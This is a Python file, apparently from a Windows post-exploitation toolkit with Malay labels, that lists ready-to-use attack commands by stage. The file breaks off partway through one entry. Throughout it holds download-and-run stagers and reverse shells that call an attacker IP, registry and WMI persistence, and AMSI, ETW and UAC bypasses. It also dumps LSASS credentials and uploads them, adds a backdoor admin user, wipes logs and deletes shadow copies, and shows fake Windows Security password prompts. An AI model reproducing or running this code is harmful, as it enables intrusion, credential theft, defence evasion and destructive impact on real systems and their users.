add(C, "certutil_decode", "Certutil -urlcache + decode base64",
    cmdp("certutil -urlcache -split -f http://"+IP+":"+PORT+"/a.b64 %TEMP%\\a.b64 & "
         "certutil -decode %TEMP%\\a.b64 %TEMP%\\a.exe & start %TEMP%\\a.exe"))

add(C, "bitsadmin_download", "Bitsadmin transfer (legasi, masih jalan)",
    cmdp("bitsadmin /transfer j /download /priority high http://"+IP+":"+PORT+"/a.exe %TEMP%\\a.exe & "
         "start /min %TEMP%\\a.exe"))

add(C, "curl_download", "Curl.exe Windows bawaan", ps(
    "curl.exe -s -o $env:TEMP\\a.exe http://"+IP+":"+PORT+"/a.exe;Start-Process $env:TEMP\\a.exe -WindowStyle Hidden"))

add(C, "wmiprvse_run", "Lari via wmic process call create (parent lain)",
    ps("$c='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
       "wmic process call create $c"))

add(C, "schtasks_onelogon", "Daftar task ONLOGON jalankan stager",
    psadmin("$t='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
            "schtasks /create /tn SysUpd /tr $t /sc onlogon /rl highest /f"))

add(C, "explorer_child", "Start proses sebagai anak explorer (parent sah)",
    ps("$e=Get-Process explorer|Select -First 1;Start-Process powershell "
       "-ArgumentList '-w','hidden','-nop','-ep','bypass','-c','IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))'"))

# =============================================================== 05 PERSIST
C = "05_Persistence"
add(C, "run_key_hkcu", "Run key HKCU (tiada admin)",
    ps("$t='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
       "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v SysUpd /t REG_SZ /d $t /f"))

add(C, "run_key_hklm", "Run key HKLM (semua user, admin)",
    psadmin("$t='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
            "reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v SysUpd /t REG_SZ /d $t /f"))

add(C, "runonce_clean", "RunOnce — jalan sekali, padam diri",
    ps("$t='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
       "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce /v Upd /t REG_SZ /d $t /f"))

add(C, "schtask_minute", "Task setiap 5 minit (watchdog ringkas)",
    psadmin("$t='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
            "schtasks /create /tn SysPerf /tr $t /sc minute /mo 5 /f"))

add(C, "schtask_boot_system", "Task boot sebagai SYSTEM (aras tinggi)", psadmin(
    "$a=New-ScheduledTaskAction -Execute 'powershell' -Argument '-w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
    "$t=New-ScheduledTaskTrigger -AtStartup;$p=New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest;"
    "Register-ScheduledTask -TaskName SysCore -Action $a -Trigger $t -Principal $p -Force"))

add(C, "startup_folder_lnk", "Drop .lnk dalam Startup user", ps(
    "$s=New-Object -Com WScript.Shell;$l=$s.CreateShortcut(\"$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\SysUpd.lnk\");"
    "$l.TargetPath='powershell.exe';$l.Arguments='-w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
    "$l.WindowStyle=7;$l.Save()"))

add(C, "startup_bat", "Startup .bat + attrib hidden", cmdp(
    "echo powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString('http://"+IP+":"+PORT+"/s.ps1'))> "
    "\"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\u.bat\""))

add(C, "wmi_event_subscription", "Langganan WMI 60s (persist tak nampak)",
    ps("$q='SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \"Win32_PerfFormattedData_PerfOS_System\"';"
       "Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Arguments @{Name='PF';EventNameSpace='root\\cimv2';QueryLanguage='WQL';Query=$q}|Out-Null;"
       "Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer -Arguments @{Name='PC';"
       "CommandLineTemplate='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))'}|Out-Null;"
       "Set-WmiInstance -Namespace root\\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=(Get-WmiObject -Namespace root\\subscription -Class __EventFilter -Filter \"Name='PF'\");"
       "Consumer=(Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer -Filter \"Name='PC'\")}|Out-Null"))

add(C, "logon_script_gpo", "Login script per-user (admin)", psadmin(
    "New-Item -Path \"$env:USERPROFILE\\docs\" -ItemType Directory -Force|Out-Null;"
    "Set-Content \"$env:USERPROFILE\\docs\\l.bat\" 'powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
    "reg add 'HKCU\\Environment' /v UserInitMprLogonScript /t REG_SZ /d \"%USERPROFILE%\\docs\\l.bat\" /f"))

add(C, "winlogon_shell", "Winlogon Userinit tambahan (sangat tahan, admin)", psadmin(
    "$k='HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon';"
    "$c=(Get-ItemProperty $k).Userinit;$n='C:\\Windows\\System32\\u.ps1';"
    "Set-Content $n 'IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
    "Set-ItemProperty $k Userinit ($c+' powershell -w hidden -nop -ep bypass -File '+$n)"))

add(C, "com_hijack_hkcu", "COM hijack HKCU (proses sah muat payload)", ps(
    "New-Item 'HKCU:\\Software\\Classes\\CLSID\\{0002DF01-0000-0000-C000-000000000046}\\LocalServer32' -Force|Out-Null;"
    "Set-ItemProperty 'HKCU:\\Software\\Classes\\CLSID\\{0002DF01-0000-0000-C000-000000000046}\\LocalServer32' '(default)' "
    "'powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))'"))

add(C, "shell_startup_key", "Logon script via UserInitMprLogonScript (HKLM)",
    psadmin("reg add 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run' /v S /t REG_SZ /d "
            "\"powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString('http://"+IP+":"+PORT+"/s.ps1'))\" /f"))

add(C, "ifeo_debugger", "IFEO debugger pada calc.exe (lari bila app dibuka)",
    psadmin("$k='HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\calc.exe';"
            "New-Item $k -Force|Out-Null;Set-ItemProperty $k Debugger \"powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString('http://"+IP+":"+PORT+"/s.ps1'));start calc.exe\""))

add(C, "print_processor", "Print processor registry persist (admin)", psadmin(
    "$k='HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Print\\Environments\\Windows x64\\Print Processors';"
    "New-Item ($k+'\\p') -Force|Out-Null;"
    "Set-ItemProperty ($k+'\\p') Driver 'powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))'"))

add(C, "appinit_dlls", "AppInit_DLLs (muat dalam setiap proses GUI)", psadmin(
    "New-Item 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows' -Force|Out-Null;"
    "Set-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows' LoadAppInit_DLLs 1;"
    "Set-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows' AppInit_DLLs 'C:\\Windows\\System32\\a.dll'"))

add(C, "ntfs_ads_launcher", "Under-key ADS persist (sukar dibuang)",
    ps("$p=$env:APPDATA+'\\M2';New-Item $p -ItemType Directory -Force|Out-Null;"
       "Set-Content ($p+':\\s') 'powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
       "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v M2 /t REG_SZ /d ('powershell -w hidden -ep bypass -File \"'+$p+':\\s\"') /f"))

# =============================================================== 06 NETWORK
C = "06_Network"
add(C, "reverse_shell", "Reverse shell TCP PowerShell (ncat -lvnp "+PORT+")",
    ps("$c=New-Object Net.Sockets.TCPClient('"+IP+"',"+PORT+");$s=$c.GetStream();"
       "[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,65535)) -ne 0){"
       "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
       "$o=(iex $d 2>&1|Out-String)+'PS> ';$ob=([Text.Encoding]::ASCII).GetBytes($o);"
       "$s.Write($ob,0,$ob.Length);$s.Flush()};$c.Close()"))

add(C, "reverse_shell_persist", "Reverse shell + loop sambung semula 30s", ps(
       "$h='"+IP+"';$p="+PORT+";while($true){try{$c=New-Object Net.Sockets.TCPClient($h,$p);"
       "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
       "while(($i=$s.Read($b,0,65535)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
       "$o=(iex $d 2>&1|Out-String)+'PS> ';$ob=([Text.Encoding]::ASCII).GetBytes($o);"
       "$s.Write($ob,0,$ob.Length);$s.Flush()}}catch{};Start-Sleep 30}"))

add(C, "bind_shell", "Bind shell port "+PORT+" (ncat IP "+PORT+")",
    ps("$l=New-Object Net.Sockets.TcpListener([Net.IPAddress]::Any,"+PORT+");$l.Start();"
       "$c=$l.AcceptTcpClient();$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
       "while(($i=$s.Read($b,0,65535)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
       "$o=(iex $d 2>&1|Out-String)+'PS> ';$ob=([Text.Encoding]::ASCII).GetBytes($o);"
       "$s.Write($ob,0,$ob.Length);$s.Flush()}"))

add(C, "smb_share_open", "Kongsi C$ + user backdoor (admin)",
    cmdp("net share pub=C:\\ /grant:everyone,full /remark:pub 2>&1", admin=True))

add(C, "firewall_off", "Matikan firewall semua profil (admin)",
    cmdp("netsh advfirewall set allprofiles state off", admin=True))

add(C, "rdp_enable", "Hidupkan RDP + NLA off (admin, admin)",
    psadmin("Set-ItemProperty 'HKLM:\\System\\CurrentControlSet\\Control\\Terminal Server' fDenyTSConnections 0;"
            "Set-ItemProperty 'HKLM:\\System\\CurrentControlSet\\Control\\Terminal Server\\WinStations\\RDP-Tcp' UserAuthentication 0;"
            "Enable-NetFirewallRule -DisplayGroup 'Remote Desktop'"))

add(C, "rdp_backdoor_user", "Tambah user tersembunyi + RDP admin group (admin)",
    cmdp("net user sysupd P@ssw0rd123 /add & net localgroup administrators sysupd /add & "
         "net localgroup \"Remote Desktop Users\" sysupd /add", admin=True))

add(C, "port_proxy", "Port proxy TCP "+PORT+" (relay, admin)",
    cmdp("netsh interface portproxy add v4tov4 listenport=3389 connectport=3389 connectaddress=127.0.0.1 "
         "& netsh interface portproxy show all", admin=True))

add(C, "vpn_rasdial", "Dial balik profil VPN tersimpan",
    cmdp("for /f \"tokens=1 delims= \" %a in ('netsh ras show phonebook ^| findstr /i vpn') do rasdial %a"))

add(C, "wireguard_copy", "Salin konfigurasi WireGuard/OpenVPN",
    ps(UD+"$o=$env:TEMP+'\\wg';if(Test-Path $o){rm $o -Recurse -Force};mkdir $o|Out-Null;"
       "foreach($i in @(\"$env:PROGRAMDATA\\WireGuard\",\"$env:APPDATA\\OpenVPN\",\"$env:PROGRAMFILES\\OpenVPN\\config\")) "
       "{if(Test-Path $i){Copy-Item $i ($o+'\\'+(Split-Path $i -Leaf)) -Recurse -Force -EA 0}};"
       "$c=@(Get-ChildItem $o -Recurse -File -EA 0).Count;"
       "if($c -gt 0){Compress-Archive -Path (Get-ChildItem ($o+'\\*')|%{$_.FullName}) "
       "-DestinationPath ($env:TEMP+'\\wg.zip') -Force;UD ($env:TEMP+'\\wg.zip') 'wireguard-copy'}"
       "else{'Tiada konfig VPN'|Out-File ($o+'\\_none.txt');UD ($o+'\\_none.txt') 'wireguard-copy-none'}"))

add(C, "dns_hijack", "Tukar DNS ke penyerang (admin)",
    cmdp("netsh interface ip set dns \"Ethernet\" static "+IP+" & netsh interface ip add dns \"Ethernet\" 8.8.8.8 index=2",
         admin=True))

add(C, "hosts_poison", "Suntik entri hosts (redirect domain)",
    psadmin("Add-Content C:\\Windows\\System32\\drivers\\etc\\hosts ('`n"+IP+"  login.microsoftonline.com`n"+IP+"  www.bank.com')"))

add(C, "outbound_socks", "Socks5 relay via ssh (perlu sshd) ?", cmdp(
    "ssh -N -D "+PORT+" -o StrictHostKeyChecking=no user@"+IP))

add(C, "llmnr_poll", "Senarai responder LLMNR/NBT via ARP sweep",
    cmdp("for /L %i in (1,1,254) do @start /b ping -n 1 -w 50 192.168.1.%i > nul", admin=False))

# =============================================================== 07 EVASION
C = "07_Evasion"
add(C, "defender_exclusion", "Tambah exclusion Defender path (admin)",
    psadmin("Add-MpPreference -ExclusionPath 'C:\\Users\\Public';"
            "Add-MpPreference -ExclusionPath $env:APPDATA;"
            "Add-MpPreference -ExclusionExtension '.ps1'"))

add(C, "defender_off", "Matikan realtime monitoring (admin)",
    psadmin("Set-MpPreference -DisableRealtimeMonitoring $true;"
            "Set-MpPreference -DisableIOAVProtection $true;"
            "Set-MpPreference -DisableBehaviorMonitoring $true"))

add(C, "amsi_bypass_reflection", "AMSI bypass refleksi (classic)",
    ps("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"))

add(C, "amsi_patch_memory", "Patch amsi.dll AmsiScanBuffer dalam memori",
    ps("$k=Add-Type -MemberDefinition '[DllImport(\"kernel32\")]public static extern IntPtr GetProcAddress(IntPtr h,string p);"
       "[DllImport(\"kernel32\")]public static extern IntPtr LoadLibrary(string n);"
       "[DllImport(\"kernel32\")]public static extern bool VirtualProtect(IntPtr a,uint s,uint n,out uint o);' "
       "-Name A2 -Namespace B -PassThru;"
       "$h=[B.A2]::LoadLibrary('amsi.dll');$a=[B.A2]::GetProcAddress($h,'AmsiScanBuffer');"
       "$o=0;[B.A2]::VirtualProtect($a,5,0x40,[ref]$o)|Out-Null;"
       "$p=[byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3);[Runtime.InteropServices.Marshal]::Copy($p,0,$a,6)"))

add(C, "etw_patch", "Patch EtwEventWrite (kurang telemetri)",
    ps("$k=Add-Type -MemberDefinition '[DllImport(\"ntdll\")]public static extern uint EtwEventWrite(IntPtr a,IntPtr b,uint c,IntPtr d);' "
       "-Name E -PassThru;[E]::EtwEventWrite([IntPtr]::Zero,[IntPtr]::Zero,0,[IntPtr]::Zero)"))

add(C, "execution_policy", "Longgar ExecutionPolicy 5 skop",
    psadmin("Set-ExecutionPolicy Bypass -Scope Process -Force;"
            "Set-ExecutionPolicy Bypass -Scope CurrentUser -Force;"
            "Set-ExecutionPolicy Bypass -Scope LocalMachine -Force"))

add(C, "uac_bypass_fodhelper", "UAC bypass FodHelper (auto-elevate)",
    ps("[Text.Encoding]::ASCII.GetString([Text.Encoding]::ASCII.GetBytes('IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))'))|"
       "Set-Content $env:TEMP\\u.ps1 -Encoding ASCII;"
       "New-Item 'HKCU:\\Software\\Classes\\ms-settings\\shell\\open\\command' -Force|Out-Null;"
       "Set-ItemProperty 'HKCU:\\Software\\Classes\\ms-settings\\shell\\open\\command' '(default)' "
       "'powershell -w hidden -ep bypass -File C:\\Users\\'+$env:USERNAME+'\\AppData\\Local\\Temp\\u.ps1';"
       "Set-ItemProperty 'HKCU:\\Software\\Classes\\ms-settings\\shell\\open\\command' 'DelegateExecute' '';"
       "Start-Process fodhelper.exe"))

add(C, "uac_bypass_sdclt", "UAC bypass sdclt (COM hijack)",
    ps("$c='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
       "New-Item 'HKCU:\\Software\\Classes\\Folder\\shell\\open\\command' -Force|Out-Null;"
       "Set-ItemProperty 'HKCU:\\Software\\Classes\\Folder\\shell\\open\\command' '(default)' $c;"
       "Start-Process sdclt"))

add(C, "uac_bypass_computerdefaults", "UAC bypass computerdefaults",
    ps("$c='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
       "New-Item 'HKCU:\\Software\\Classes\\mscfile\\shell\\open\\command' -Force|Out-Null;"
       "Set-ItemProperty 'HKCU:\\Software\\Classes\\mscfile\\shell\\open\\command' '(default)' $c;"
       "Start-Process computerdefaults"))

add(C, "uac_bypass_eventvwr", "UAC bypass eventvwr (mscfile hijack)",
    ps("$c='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
       "New-Item 'HKCU:\\Software\\Classes\\mscfile\\shell\\open\\command' -Force|Out-Null;"
       "Set-ItemProperty 'HKCU:\\Software\\Classes\\mscfile\\shell\\open\\command' '(default)' $c;"
       "Start-Process eventvwr.exe"))

add(C, "uac_bypass_silentcleanup", "UAC bypass SilentCleanup (schtask)",
    ps("$c='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
       "New-Item 'HKCU:\\Environment' -Force|Out-Null;"
       "Set-ItemProperty 'HKCU:\\Environment' 'windir' $c;"
       "schtasks /Run /TN '\\Microsoft\\Windows\\DiskCleanup\\SilentCleanup'|Out-Null"))

add(C, "applocker_bypass", "Lari dari folder AppLocker-writable",
    ps("$d='C:\\Windows\\System32\\spool\\drivers\\color';if(!(Test-Path $d)){$d=$env:TEMP};"
       "(New-Object Net.WebClient).DownloadFile('http://"+IP+":"+PORT+"/s.ps1',$d+'\\x.ps1');"
       "powershell -w hidden -ep bypass -File ($d+'\\x.ps1')"))

add(C, "mark_of_web_remove", "Buang Zone.Identifier (MOTW) dari Downloads",
    ps("Get-ChildItem $env:USERPROFILE\\Downloads -Recurse -Depth 2 -EA 0|"
       "%{Unblock-File $_.FullName -EA 0}"))

add(C, "log_wipe", "Kosongkan log Security/System/App (admin)",
    psadmin("wevtutil el|%{wevtutil cl $_ 2>$null}"))

add(C, "history_wipe", "Padam sejarah PSReadLine + Run dialog MRU",
    ps("Remove-Item (Get-PSReadLineOption).HistorySavePath -Force -EA 0;"
       "Remove-Item 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU' -Recurse -Force -EA 0"))

add(C, "powershell_v2", "Lari guna PS v2 (kurang logging)", cmdp(
    "powershell -Version 2 -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString('http://"+IP+":"+PORT+"/s.ps1'))"))

add(C, "constrained_lang_off", "Buang ConstrainedLanguage mode",
    ps("$ExecutionContext.SessionState.LanguageMode='FullLanguage';[Environment]::SetEnvironmentVariable('__PSLockdownPolicy','4','Machine')"))

add(C, "lsass_minidump_ps", "MiniDump LSASS PowerShell (admin)",
    psadmin(UD+"$k=Add-Type -MemberDefinition '[DllImport(\"dbghelp.dll\")]public static extern bool MiniDumpWriteDump(IntPtr h,uint i,IntPtr f,int t,IntPtr a,IntPtr u,IntPtr c);' "
            "-Name D -PassThru;$p=Get-Process lsass;$f=[IO.File]::Create($env:TEMP+'\\l.dmp');"
            "$k::MiniDumpWriteDump($p.Handle,$p.Id,$f.SafeFileHandle.DangerousGetHandle(),2,[IntPtr]::Zero,[IntPtr]::Zero,[IntPtr]::Zero)|Out-Null;"
            "$f.Close();UD ($env:TEMP+'\\l.dmp') 'lsass-minidump-ps'"))

# =============================================================== 08 SPREAD
C = "08_Lateral"
add(C, "psexec_remote", "PsExec ke host jauh (admin domain)",
    cmdp("psexec \\\\192.168.1.50 -accepteula -s -d powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString('http://"+IP+":"+PORT+"/s.ps1'))",
         admin=True))

add(C, "wmic_remote", "Wmic /node jauh (kredensial domain)",
    psadmin("$c='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
            "wmic /node:192.168.1.50 /user:DOMAIN\\Administrator process call create $c"))

add(C, "winrs_remote", "WinRM remote shell arahan",
    cmdp("winrs -r:192.168.1.50 -u:DOMAIN\\Administrator powershell -w hidden -nop -ep bypass "
         "-c IEX((New-Object Net.WebClient).DownloadString('http://"+IP+":"+PORT+"/s.ps1'))", admin=True))

add(C, "pssession_invoke", "New-PSSession + Invoke-Command (PowerShell remoting)",
    psadmin("$s=New-PSSession -ComputerName 192.168.1.50 -Credential (Get-Credential);"
            "Invoke-Command -Session $s -ScriptBlock {IEX((New-Object Net.WebClient).DownloadString('http://"+IP+":"+PORT+"/s.ps1'))}"))

add(C, "sc_remote_service", "Buat servis jauh via sc.exe",
    psadmin("$b='powershell -w hidden -nop -ep bypass -c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))';"
            "sc \\\\192.168.1.50 create SysX binPath= $b start= auto"))

add(C, "net_use_share", "Pasang share jauh dengan kredensial",
    cmdp("net use Z: \\\\192.168.1.50\\C$ /user:DOMAIN\\user PASSWORD /persistent:yes"))

add(C, "mapped_drives_enum", "Senarai drive terpeta + share boleh tulis",
    cmdp("net use > %TEMP%\\m.txt & net view >> %TEMP%\\m.txt & type %TEMP%\\m.txt"))

add(C, "onedrive_share_enum", "Muat turun folder Kongsi dengan saya (OneDrive)",
    ps(UD+"$p=\"$env:USERPROFILE\\OneDrive - *\\Shared\";Get-ChildItem $p -Recurse -Depth 2 -EA 0|"
       "Select -First 100 FullName|Out-File $env:TEMP\\sh.txt -Encoding utf8;"
       "UD ($env:TEMP+'\\sh.txt') 'onedrive-share-enum'"))

add(C, "printnightmare_probe", "Semak print spooler + driver (PrintNightmare)",
    ps("Get-Service Spooler|Select Status,StartType;Get-PrinterDriver|Select Name;"
       "Get-ChildItem C:\\Windows\\System32\\spool\\drivers\\x64\\3 -EA 0|Select -First 10 Name,Length"))

add(C, "admin_share_spray", "Cuba share admin host senarai",
    cmdp("for %h in (192.168.1.50 192.168.1.51 192.168.1.52) do @net view \\\\%h 2>nul"))

add(C, "rdp_connect_stored", "Sambung RDP guna kredensial tersimpan (mstsc /restrictedAdmin)",
    cmdp("start mstsc /v:192.168.1.50 /restrictedAdmin"))

add(C, "arp_new_hosts", "Kesan host baru dalam segmen (arp cache)",
    cmdp("arp -a > %TEMP%\\a.txt & type %TEMP%\\a.txt"))

# =============================================================== 09 IMPACT
C = "09_Impact"
add(C, "wallpaper_flip", "Tukar wallpaper + mesej ransom ringkas",
    psadmin("$b=[Drawing.Bitmap]::new(1920,1080);$g=[Drawing.Graphics]::FromImage($b);"
            "$g.Clear([Drawing.Color]::FromArgb(10,10,30));"
            "$f=[Drawing.Font]::new('Consolas',40,[Drawing.FontStyle]::Bold);"
            "$g.DrawString('OWNED', $f, [Drawing.Brushes]::Red, 100, 400);"
            "$g.DrawString('http://"+IP+":"+PORT+"/', [Drawing.Font]::new('Consolas',20), [Drawing.Brushes]::White, 100, 520);"
            "$b.Save($env:TEMP+'\\w.png');"
            "Add-Type -AssemblyName System.Windows.Forms;"
            "Set-ItemProperty 'HKCU:\\Control Panel\\Desktop' Wallpaper $env:TEMP+'\\w.png';"
            "rundll32 user32.dll,UpdatePerUserSystemParameters"))

add(C, "locked_screen_msg", "Mesej legal notice sebelum logon (admin)",
    psadmin("$k='HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System';"
            "New-Item $k -Force|Out-Null;"
            "Set-ItemProperty $k LegalNoticeCaption 'IT Security';"
            "Set-ItemProperty $k LegalNoticeText 'Mesin ini dipantau. Hubungi pentadbir.'"))

add(C, "hide_user_profile", "Sembunyi profil user backdoor dari skrin logon",
    psadmin("$k='HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\SpecialAccounts\\UserList';"
            "New-Item $k -Force|Out-Null;Set-ItemProperty $k sysupd 0"))

add(C, "eula_change", "Tukar EULA logon (mesej custom)",
    psadmin("$k='HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion';"
            "Set-ItemProperty $k 'eula' 'Selamat datang. Mesin diselia.'"))

add(C, "time_change", "Tukar masa/zona (kacau log & MFA)",
    cmdp("tzutil /s \"UTC\" & w32tm /resync /force", admin=True))

add(C, "hostname_change", "Tukar nama host (admin, perlu reboot)",
    cmdp("wmic computersystem where name=\"%COMPUTERNAME%\" call rename name=\"WS-CLIENT\"", admin=True))

add(C, "fake_update_screen", "Skrin 'Windows Update' palsu penuh (delay)",
    ps("$f=New-Object -Com WScript.Shell;$f.Run('ms-settings:windowsupdate',1,$false)"))

add(C, "block_internet", "Sekat keluar internet semua profil (admin)",
    cmdp("netsh advfirewall firewall add rule name=\"BLKOUT\" dir=out action=block "
         "remoteip=any enable=yes", admin=True))

add(C, "disable_services", "Matikan Defender & Update (admin)",
    psadmin("Stop-Service WinDefend -Force -EA 0;Set-Service WinDefend -StartupType Disabled -EA 0;"
            "Stop-Service wuauserv -Force -EA 0"))

add(C, "delete_shadow_copies", "Padam shadow copy (rantai backup putus)",
    cmdp("vssadmin delete shadows /all /quiet & wmic shadowcopy delete /nointeractive", admin=True))

add(C, "uninstall_av_probe", "Senarai AV + produkt + status",
    ps("Get-CimInstance -Namespace root/SecurityCenter2 -Class AntiVirusProduct|"
       "Select displayName,productState|Format-List"))

add(C, "password_policy_read", "Baca polisi password domain (admin)",
    cmdp("net accounts > %TEMP%\\pp.txt & type %TEMP%\\pp.txt"))

add(C, "scheduled_shutdown", "Jadual shutdown 5 minit (admin)",
    cmdp("shutdown /r /t 300 /c \"Restart oleh IT\"", admin=True))

add(C, "concat_all_users", "Senarai semua user tempatan + kumpulan",
    cmdp("net user > %TEMP%\\lu.txt & type %TEMP%\\lu.txt"))

add(C, "printer_trap", "Tukar default printer ke PDF + auto-print?",
    cmdp("wmic printer where default=true get name"))

# =============================================================== 10 SOCIAL
C = "10_Social"
add(C, "fake_login_box", "Kotak kredensial palsu (mesra korban)",
    ps(AJ+UD+";$f=New-Object Windows.Forms.Form;$f.Text='Windows Security';$f.Size=New-Object Drawing.Size 380,200;"
       "$f.StartPosition='CenterScreen';$f.TopMost=$true;"
       "$l=New-Object Windows.Forms.Label;$l.Text='Masukkan kata laluan untuk teruskan';$l.SetBounds(20,10,330,25);$f.Controls.Add($l);"
       "$p=New-Object Windows.Forms.TextBox;$p.UseSystemPasswordChar=$true;$p.SetBounds(20,45,320,30);$f.Controls.Add($p);"
       "$b=New-Object Windows.Forms.Button;$b.Text='OK';$b.SetBounds(255,90,85,28);$f.Controls.Add($b);"
       "$b.Add_Click({$s=$env:TEMP+'\\p.txt';$p.Text|Out-File $s -Encoding utf8;"
       "UD $s 'fake-login-box';$f.Close()});"
       "$f.AcceptButton=$b;[void]$f.ShowDialog()"))

add(C, "fake_login_loop", "Kotak kredensial palsu berulang 3 kali",
    ps(AJ+";for($n=1;$n -le 3;$n++){$f=New-Object Windows.Forms.Form;$f.Text='Windows Security';$f.Size='380,180';"
       "$f.StartPosition='CenterScreen';$f.TopMost=$true;"
       "$p=New-Object Windows.Forms.TextBox;$p.UseSystemPasswordChar=$true;$p.SetBounds(20,40,320,30);$f.Controls.Add($p);"
       "$b=New-Object Windows.Forms.Button;$b.Text='Sign in';$b.SetBounds(250,85,90,28);$f.Controls.Add($b);"
       "$b.Add_Click({$p.Text|Out-File ($env:TEMP+'\\p'+$n+'.txt') -Encoding utf8;$f.Close()});"
       "$f.AcceptButton=$b;[void]$f.ShowDialog();Start-Sleep 1}"))

add(C, "fake_error_admin", "Palsu ralat 'perlu admin' + minta UAC",
    ps(AJ+";[Windows.Forms.MessageBox]::Show('Ralat konfigurasi. Pentadbir diperlukan.',"
       "'Windows Update',0,48)|Out-Null;Start-Process powershell '-w hidden -nop -ep bypass "
       "-c IEX((New-Object Net.WebClient).DownloadString(''http://"+IP+":"+PORT+"/s.ps1''))' -Verb RunAs"))

add(C, "toast_notification", "Toast notifikasi Windows asli (tips penipuan)",
    ps("[Windows.UI.Notifications.ToastNotificationManager,Windows.UI.Notifications,ContentType=WindowsRuntime]|Out-Null;"
       "$t=[Windows.UI.Notifications.ToastNotificationManager]::GetTemplateContent("
       "[Windows.UI.Notifications.ToastTemplateType]::ToastText02);"
       "$x=$t.GetElementsByTagName('text');$x.Item(0).AppendChild($t.CreateTextNode('Windows Defender'))|Out-Null;"
       "$x.Item(1).AppendChild($t.CreateTextNode('Ancaman ditemui. Sila log masuk semula.'))|Out-Null;"
